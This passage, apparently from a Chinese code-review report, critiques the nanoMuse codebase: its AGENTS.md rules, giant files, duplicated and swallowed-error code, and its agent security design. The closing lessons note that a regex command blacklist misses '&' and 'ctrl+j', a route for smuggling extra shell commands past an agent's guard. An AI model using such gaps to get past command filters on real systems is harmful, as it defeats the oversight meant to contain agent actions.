2. **`AGENTS.md` 里的两段“不打自招”奇文**：
   - **反 AI 腔调伪装令（`AGENTS.md:68`）**：明令禁止输出破折号（`No em or en dashes`），并点名封杀中文大模型高频黑话 **`"avoids 颠覆, 王炸, 保姆级, 一键 and 赋能"`**；
   - **逆向抓包 Meta Muse 封口令（`AGENTS.md:75`）**：白纸黑字警告协作者与编码 Agent：**`"Some material stays out of the repository. Muse's system prompt, Meta's brand screenshots, anything decompiled or intercepted from the Muse app..."`**！
3. **失控的万行级上帝文件与千行单函数**：
   - `ChatViewModel.kt`：**12,927 行**；`SelectableMarkdownView.swift`：**9,168 行**；`ContentView.swift`：**8,074 行**；`ChatStore.swift`：**7,527 行**；`cloud.ts`：**5,781 行**；`cloud/service.py`：**4,497 行**；`cloud/db.py`：**4,383 行**；`ConnectionsScreen.tsx`：**4,021 行**；`server/service.py`：**3,949 行**（单类 157 个方法）；
   - `nanomuse/server/api.py:551-2268`：**单个 `def create_app()` 函数长达 1,718 行，内部嵌套定义了 191 个闭包函数**！
4. **一眼看穿的 AI 复制粘贴痕迹与 2,848 处静默吞错**：
   - `nanomuse/server/service.py:2624-2625` 连续两行逐字重复同一句生成代码：
     ```python
     + (f", due: {g.due}" if g.due else "")
     + (f", due: {g.due}" if g.due else "")
     ```
   - `llm/chatgpt.py:60-68` 与 `gemini_oauth.py:47-51` 里硬编码塞入了虚构模型代号 `"gpt-6.1-sol"`、`"gpt-6-luna"`、`"gemini-3.8-flash"`；
   - 全仓累计 **2,848 处宽泛异常吞噬**（Python 216 处 `except Exception` / 173 处 `# noqa: BLE001`、TS 229 处空 `catch`、Kotlin 766 处 `runCatching`、Swift 1,637 处 `try?`）；以及同一个 React 组件 `Connectors.tsx:70, 91, 377` 内同时挂 `1.5s`、`8s`、`15s` 三个 `setInterval` 轮询器！

---

## 6. 对 `chatter` 的反面警示总结

`nanoMuse` 以 86 万行代码的惨痛代价替我们把“高校课题组式全平台大跃进”的所有雷区全部踩爆了一遍：
1. **宁做一套真正在本机立得住的单内核（Tauri 薄壳 + 唯一本地单写者守护进程），绝不搞四套语言各写一遍 Agent 循环的换皮缝合怪**；
2. **云端中继（Relay）如果做不到真正的零明文暂存 / 端到端加密（E2EE），就绝不要碰用户的对话正文、记忆 Markdown 与 BYOK 私钥**——更绝不能干出“拦截用户自有 API Key 流量静默上传云端后台”这种自毁信任底线的事；
3. **安全边界必须是结构性的能力裁剪（不给裸宿主机 Shell、不给全局模拟键鼠 Computer Use、受控只读桥 + 接触外部不可信输入后强制升级触发 `Step` 内 `Approval` 门禁）**，而不是先给齐所有危险特权再指望靠 1-bit 内存布尔值和漏掉 `&` / `ctrl+j` 的正则黑名单去发论文吹“确定性污点追踪”。
